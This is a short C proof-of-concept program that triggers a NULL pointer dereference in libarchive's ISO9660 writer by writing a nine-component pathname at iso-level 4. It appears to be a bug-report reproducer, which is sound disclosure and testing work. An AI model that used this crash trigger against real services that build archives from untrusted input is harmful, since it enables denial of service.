#include <stdio.h>
#include <string.h>
#include <sys/stat.h>
#include <archive.h>
#include <archive_entry.h>

#define DIR_DEPTH 9		/* >= 9 components triggers it; 8 is fine */

int main(void)
{
	struct archive *a;
	struct archive_entry *e;
	char path[512];
	int i;

	/*
	 * Build a pathname made of DIR_DEPTH components, e.g.
	 *   abc/bcd/cde/def/efg/fgh/ghi/hij/ijk
	 * The first DIR_DEPTH-1 components implicitly become directories,
	 * the last one is a zero sized regular file.  Nothing else is needed.
	 */
	path[0] = '\0';
	for (i = 0; i < DIR_DEPTH; i++) {
		char comp[8];
		int j;
		if (i)
			strcat(path, "/");
		for (j = 0; j < 3; j++)
			comp[j] = (char)('a' + (char)((i + j) % 26));
		comp[3] = '\0';
		strcat(path, comp);
	}

	printf("libarchive iso9660 writer NULL deref PoC\n");
	printf("pathname: %s (%d components)\n", path, DIR_DEPTH);
	fflush(stdout);

	a = archive_write_new();
	if (a == NULL) {
		printf("archive_write_new failed\n");
		return 1;
	}
	archive_write_set_format_iso9660(a);
	archive_write_add_filter_none(a);

	/* The only non-default option that is required. */
	archive_write_set_option(a, "iso9660", "iso-level", "4");

	if (archive_write_open_filename(a, "/dev/null") != ARCHIVE_OK) {
		printf("open failed: %s\n", archive_error_string(a));
		return 1;
	}

	e = archive_entry_new();
	archive_entry_set_pathname(e, path);
	archive_entry_set_mode(e, S_IFREG | 0644);
	archive_entry_set_size(e, 0);
	if (archive_write_header(a, e) != ARCHIVE_OK)
		printf("write_header: %s\n", archive_error_string(a));
	archive_entry_free(e);

	printf("calling archive_write_close() ...\n");
	fflush(stdout);

	/* <-- crash here */
	if (archive_write_close(a) != ARCHIVE_OK)
		printf("close: %s\n", archive_error_string(a));

	archive_write_free(a);
	printf("no crash (unexpected)\n");
	return 0;
}
